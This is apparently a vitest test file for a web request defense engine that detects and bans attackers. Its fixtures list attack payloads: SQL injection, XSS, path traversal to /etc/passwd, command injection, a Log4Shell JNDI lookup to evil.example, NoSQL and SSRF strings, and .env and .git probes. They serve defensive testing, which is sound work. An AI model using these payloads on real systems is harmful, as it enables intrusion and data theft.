import { describe, expect, it } from "vitest";
import { DefenseEngine, type DefenseConfig } from "./engine";
import { flattenBody } from "./middleware";
import { buildReport } from "./report";
import { normalize, scanRequest } from "./rules";

const ATTACKER = "203.0.113.50";

function makeEngine(overrides: Partial<DefenseConfig> = {}) {
  const clock = { t: 1_700_000_000_000 };
  const engine = new DefenseEngine({ now: () => clock.t, ...overrides });
  return { engine, clock };
}

const scan = (parts: Partial<Parameters<typeof scanRequest>[0]>) =>
  scanRequest({ path: "/", query: "", body: "", userAgent: "", ...parts });

describe("signature detection", () => {
  const attacks: Array<[string, Partial<Parameters<typeof scanRequest>[0]>, string]> = [
    ["union select", { query: "id=1 UNION SELECT password FROM users" }, "sqli"],
    ["tautology", { query: "id=1%27%20OR%20%271%27=%271" }, "sqli"],
    ["numeric tautology", { query: "id=1 or 1=1" }, "sqli"],
    ["comment evasion", { query: "id=1/**/UNION/**/SELECT/**/1" }, "sqli"],
    ["stacked query", { query: "s=1;DROP TABLE users" }, "sqli"],
    ["time-based", { body: "1 AND SLEEP(5)" }, "sqli"],
    ["script tag", { query: "q=%3Cscript%3Ealert(1)%3C/script%3E" }, "xss"],
    ["event handler", { body: "<img src=x onerror=alert(1)>" }, "xss"],
    ["html-entity script", { body: "&lt;script&gt;alert(1)&lt;/script&gt;" }, "xss"],
    ["dot-dot path", { path: "/static/../../etc/passwd" }, "traversal"],
    ["encoded traversal", { query: "file=..%2F..%2Fsecret" }, "traversal"],
    ["double-encoded traversal", { query: "file=%252e%252e%252fetc%252fpasswd" }, "traversal"],
    ["command chain", { query: "host=1.1.1.1;cat /etc/hosts" }, "cmdi"],
    ["command substitution", { body: "name=$(whoami)" }, "cmdi"],
    ["log4shell header", { userAgent: "${jndi:ldap://evil.example/a}" }, "rce"],
    ["prototype pollution", { body: "__proto__" }, "rce"],
    ["nosql operator", { query: "user[$ne]=x" }, "nosqli"],
    ["cloud metadata", { query: "url=http://169.254.169.254/latest/meta-data/" }, "ssrf"],
    ["env probe", { path: "/.env" }, "probe"],
    ["git probe", { path: "/.git/config" }, "probe"],
    ["scanner ua", { userAgent: "sqlmap/1.8#stable" }, "scanner"],
  ];

  it.each(attacks)("detects %s", (_name, parts, category) => {
    const matches = scan(parts);
    expect(matches.length).toBeGreaterThan(0);
    expect(matches.map(m => m.rule.category)).toContain(category);
  });

  const benign: Array<[string, Partial<Parameters<typeof scanRequest>[0]>]> = [
    ["dashboard page", { path: "/defense" }],
    ["trpc batch query", {
      path: "/api/trpc/agents.getAll,agents.getLeaderboard",
      query: "batch=1&input=%7B%220%22%3A%7B%22json%22%3Anull%7D%2C%221%22%3A%7B%22json%22%3A%7B%22limit%22%3A10%7D%7D%7D",
    }],
    ["vite module", { path: "/node_modules/.vite/deps/react.js", query: "v=7c1a9f02" }],
    ["vite source", { path: "/src/main.tsx", query: "v=abc123&id=5" }],
    ["plain prose body", { body: "Hello, I would like to select a plan and update my order. Thanks!" }],
    ["search with ampersand", { query: "q=cats & dogs&page=2&id=17" }],
    ["apostrophe name", { body: "O'Brien and D'Angelo" }],
    ["normal browser", { userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0 Safari/537.36" }],
  ];

  it.each(benign)("does not flag %s", (_name, parts) => {
    expect(scan(parts)).toEqual([]);
  });

  it("normalizes case, encoding and null bytes", () => {
    expect(normalize("%3CScRiPt%3E")).toBe("<script>");
    expect(normalize("a%00b")).toBe("ab");
    expect(normalize("a+b", true)).toBe("a b");
    expect(normalize("%E0%A4%A")).toBeTypeOf("string"); // malformed escape must not throw
  });

  it("flattens nested bodies including keys", () => {
    const text = flattenBody({ user: { $ne: null }, tags: ["a", "<script>"] });
    expect(text.split("\n")).toEqual(["user", "$ne", "tags", "a", "<script>"]);
    expect(scan({ body: text }).map(m => m.rule.category)).toEqual(
      expect.arrayContaining(["xss", "nosqli"])
    );
  });
});

describe("automatic response", () => {
  it("allows normal traffic and counts it", () => {
    const { engine } = makeEngine();
    expect(engine.gate(ATTACKER).allow).toBe(true);
    expect(engine.inspect({ ip: ATTACKER, method: "GET", path: "/" }).allow).toBe(true);
    const snap = engine.snapshot();
    expect(snap.totals).toMatchObject({ requests: 1, allowed: 1, blocked: 0, threats: 0 });
    expect(snap.threatLevel).toBe("low");
  });

  it("blocks the first malicious request and bans a repeat offender", () => {
    const { engine, clock } = makeEngine();
    const attack = { ip: ATTACKER, method: "GET", path: "/api", query: "id=1 union select 1" };

    const first = engine.inspect(attack);
    expect(first.allow).toBe(false);
    expect(first.event?.action).toBe("blocked");
    expect(engine.isBanned(ATTACKER)).toBe(false);

    clock.t += 1_000;
    const second = engine.inspect(attack);
    expect(second.event?.action).toBe("banned");
    expect(engine.isBanned(ATTACKER)).toBe(true);

    // Once banned, even a harmless request is rejected at the gate.
    const gate = engine.gate(ATTACKER);
    expect(gate.allow).toBe(false);
    if (!gate.allow) {
      expect(gate.status).toBe(403);
      expect(gate.retryAfterSec).toBeGreaterThan(0);
    }
    expect(engine.snapshot().bans[0]).toMatchObject({ ip: ATTACKER, offense: 1, rejected: 1 });
  });

  it("expires bans and escalates the duration for repeat offenders", () => {
    const { engine, clock } = makeEngine({ banDurationsMs: [60_000, 600_000] });
    const attack = { ip: ATTACKER, method: "GET", path: "/", query: "x=;cat /etc/passwd" };

    engine.inspect(attack);
    engine.inspect(attack);
    const firstBan = engine.snapshot().bans[0];
    expect(firstBan.until - firstBan.since).toBe(60_000);

    clock.t += 61_000;
    expect(engine.isBanned(ATTACKER)).toBe(false);
    expect(engine.gate(ATTACKER).allow).toBe(true);

    engine.inspect(attack);
    engine.inspect(attack);
    const secondBan = engine.snapshot().bans[0];
    expect(secondBan.offense).toBe(2);
    expect(secondBan.until - secondBan.since).toBe(600_000);
  });

  it("lets threat score decay so isolated hits do not add up forever", () => {
    const { engine, clock } = makeEngine();
    const probe = { ip: ATTACKER, method: "GET", path: "/.env" };
    for (let i = 0; i < 3; i++) {
      engine.inspect(probe);
      clock.t += 60 * 60_000; // one hit an hour
    }
    expect(engine.isBanned(ATTACKER)).toBe(false);
    // ...but a burst of probes does get banned.
    for (let i = 0; i < 4; i++) engine.inspect(probe);
    expect(engine.isBanned(ATTACKER)).toBe(true);
  });

  it("bans a request flood and answers 429", () => {
    const { engine } = makeEngine({ floodLimit: 20 });
    let denied: ReturnType<typeof engine.gate> | undefined;
    for (let i = 0; i < 25; i++) {
      const gate = engine.gate(ATTACKER);
      if (!gate.allow && !denied) denied = gate;
    }
    expect(denied).toMatchObject({ allow: false, status: 429 });
    expect(engine.isBanned(ATTACKER)).toBe(true);
    expect(engine.snapshot().categories.flood).toBe(1);
  });

  it("does not treat steady traffic under the limit as a flood", () => {
    const { engine, clock } = makeEngine({ floodLimit: 20, floodWindowMs: 10_000 });
    for (let i = 0; i < 200; i++) {
      expect(engine.gate(ATTACKER).allow).toBe(true);
      clock.t += 1_000;
    }
    expect(engine.snapshot().totals.threats).toBe(0);
  });

  it("bans brute force after repeated failed logins", () => {
    const { engine } = makeEngine({ authFailLimit: 5 });
    for (let i = 0; i < 4; i++) engine.recordResponse(ATTACKER, 401, "/api/login");
    expect(engine.isBanned(ATTACKER)).toBe(false);
    engine.recordResponse(ATTACKER, 401, "/api/login");
    expect(engine.isBanned(ATTACKER)).toBe(true);
    expect(engine.snapshot().bans[0].category).toBe("bruteforce");
  });

  it("bans path enumeration after many 404s", () => {
    const { engine } = makeEngine({ notFoundLimit: 10 });
    for (let i = 0; i < 10; i++) engine.recordResponse(ATTACKER, 404, `/guess-${i}`);
    expect(engine.snapshot().bans[0]?.category).toBe("enumeration");
  });

  it("monitor mode detects but never blocks or bans", () => {
    const { engine } = makeEngine({ mode: "monitor", floodLimit: 5 });
    for (let i = 0; i < 5; i++) {
      const res = engine.inspect({ ip: ATTACKER, method: "GET", path: "/", query: "q=<script>" });
      expect(res.allow).toBe(true);
    }
    for (let i = 0; i < 10; i++) expect(engine.gate(ATTACKER).allow).toBe(true);
    const snap = engine.snapshot();
    expect(snap.totals.threats).toBeGreaterThan(0);
    expect(snap.totals.blocked).toBe(0);
    expect(snap.bans).toEqual([]);
    expect(snap.incidents.every(i => i.action === "observed")).toBe(true);
  });

  it("blocks attacks from allowlisted sources but never bans them", () => {
    const { engine } = makeEngine({ floodLimit: 5 });
    for (let i = 0; i < 6; i++) {
      const res = engine.inspect({ ip: "127.0.0.1", method: "GET", path: "/", query: "a=1 union select 2" });
      expect(res.allow).toBe(false);
    }
    for (let i = 0; i < 50; i++) expect(engine.gate("::ffff:127.0.0.1").allow).toBe(true);
    expect(engine.isBanned("127.0.0.1")).toBe(false);
  });

  it("supports manual unban and emits lifecycle events", () => {
    const { engine } = makeEngine({ authFailLimit: 1 });
    const seen: string[] = [];
    engine.on("event", e => seen.push(`event:${e.category}:${e.action}`));
    engine.on("ban", b => seen.push(`ban:${b.ip}`));
    engine.on("unban", u => seen.push(`unban:${u.reason}`));

    engine.recordResponse(ATTACKER, 401, "/login");
    expect(engine.unban(ATTACKER)).toBe(true);
    expect(engine.unban(ATTACKER)).toBe(false);
    expect(engine.gate(ATTACKER).allow).toBe(true);
    expect(seen).toEqual([`ban:${ATTACKER}`, "event:bruteforce:banned", "unban:manual"]);
  });

  it("groups repeated hits into one incident and throttles the event feed", () => {
    const { engine } = makeEngine({ mode: "monitor" });
    for (let i = 0; i < 50; i++) {
      engine.inspect({ ip: ATTACKER, method: "GET", path: "/", query: "q=<script>" });
    }
    const snap = engine.snapshot();
    expect(snap.incidents).toHaveLength(1);
    expect(snap.incidents[0].count).toBe(50);
    expect(engine.recentEvents()).toHaveLength(1);
    expect(snap.totals.threats).toBe(50);
  });

  it("stays bounded when attacked from many addresses", () => {
    const { engine } = makeEngine();
    for (let i = 0; i < 25_000; i++) {
      engine.gate(`10.${(i >> 16) & 255}.${(i >> 8) & 255}.${i & 255}`);
    }
    expect(engine.snapshot().totals.trackedIps).toBeLessThanOrEqual(20_000);
  });
});

describe("reporting", () => {
  it("summarizes activity and neutralizes markdown in attacker-controlled text", () => {
    const { engine } = makeEngine();
    engine.inspect({ ip: ATTACKER, method: "GET", path: "/a|b`c", query: "q=<script>|`x`" });
    engine.inspect({ ip: ATTACKER, method: "GET", path: "/", query: "id=1 union select 1", synthetic: true });
    const report = buildReport(engine.snapshot(), engine.recentEvents());

    expect(report).toContain("# Shield Defense Report");
    expect(report).toContain("Cross-Site Scripting");
    expect(report).toContain("SQL Injection");
    expect(report).toContain(`\`${ATTACKER}\``);
    expect(report).toContain("BANNED");
    expect(report).toContain("parameterized statements");
    expect(report).not.toContain("a|b`c");
  });

  it("reports a quiet period cleanly", () => {
    const { engine } = makeEngine();
    const report = buildReport(engine.snapshot(), []);
    expect(report).toContain("No attacks detected");
    expect(report).toContain("No action required");
  });
});
